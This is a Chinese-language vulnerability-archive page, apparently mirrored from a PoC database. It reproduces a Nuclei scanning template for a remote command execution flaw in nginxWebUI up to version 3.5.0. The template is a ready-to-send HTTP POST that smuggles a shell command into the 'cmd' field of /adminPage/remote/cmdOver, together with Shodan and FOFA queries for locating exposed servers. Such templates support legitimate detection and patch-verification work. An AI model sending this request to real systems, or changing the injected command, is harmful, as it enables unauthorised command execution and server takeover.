---
title: 'nginx-webui-rce: nginxWebUI ≤ 3.5.0 - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: nginx
product: nginxWebUI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-webui-rce.yaml
biupoc_url: https://poc.biu.life/ti/9VsIqp2Ib8LCoSSdAohbn0MyWwPSFeIDwkWB0nT9CAGP4WI5cF3qepRSNj5zyG_Jzw71_3Mcz93Vzjcpv0gIdbAHTMzJrWJlOgeBuE8d0rgvmoYDyxU
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_webui_rce/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-webui-rce.yaml
- https://medium.com/@tvvzvpb186/0day-vulnerability-found-in-nginxwebui-remote-code-execution-rce-exploit-04ded20f090f
- https://s4e.io/tools/nginx-webui-remote-code-execution
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
- https://s4e.io/tools/nginxwebui-runcmd-remote-code-execution-scanner
- https://github.com/advisories/GHSA-vv7j-vvrr-xfwr
- https://www.ctfiot.com/122889.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
---

# nginx-webui-rce: nginxWebUI ≤ 3.5.0 - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9VsIqp2Ib8LCoSSdAohbn0MyWwPSFeIDwkWB0nT9CAGP4WI5cF3qepRSNj5zyG_Jzw71_3Mcz93Vzjcpv0gIdbAHTMzJrWJlOgeBuE8d0rgvmoYDyxU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nginxWebUI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a command execution vulnerability in the nginxWebUI backend. After logging in to the backend, the attacker can execute any command to obtain server permissions.

## PoC

```yaml
id: nginx-webui-rce

info:
  name: nginxWebUI ≤ 3.5.0 - Remote Command Execution
  author: ritikchaddha
  severity: critical
  description: |
    There is a command execution vulnerability in the nginxWebUI backend. After logging in to the backend, the attacker can execute any command to obtain server permissions.
  reference:
    - https://forum.butian.net/article/243
  metadata:
    max-request: 1
    shodan-query: title="nginxwebui"
    fofa-query: title="nginxwebui"
  tags: nginx,nginxwebui,webui,rce,vuln

http:
  - raw:
      - |
        POST /adminPage/remote/cmdOver HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        remoteId=local&cmd=start|id&interval=1

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'uid=\d+\(([^)]+)\) gid=\d+\(([^)]+)\)'

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009c48041db76a0cb45f9614d46b57899c720eef6c911ba33429cc899fedf212b402201d576775da535c0afd8540f3277080f5961c2363c1384753188612307b0f2ebb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginx-webui-rce-nginxwebui-3-5-0-remote-command-execution.yaml`](../../pocs/2025/2025_nginx-webui-rce-nginxwebui-3-5-0-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-webui-rce.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_webui_rce/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-webui-rce.yaml
- https://medium.com/@tvvzvpb186/0day-vulnerability-found-in-nginxwebui-remote-code-execution-rce-exploit-04ded20f090f
- https://s4e.io/tools/nginx-webui-remote-code-execution
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
- https://s4e.io/tools/nginxwebui-runcmd-remote-code-execution-scanner
- https://github.com/advisories/GHSA-vv7j-vvrr-xfwr
- https://www.ctfiot.com/122889.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
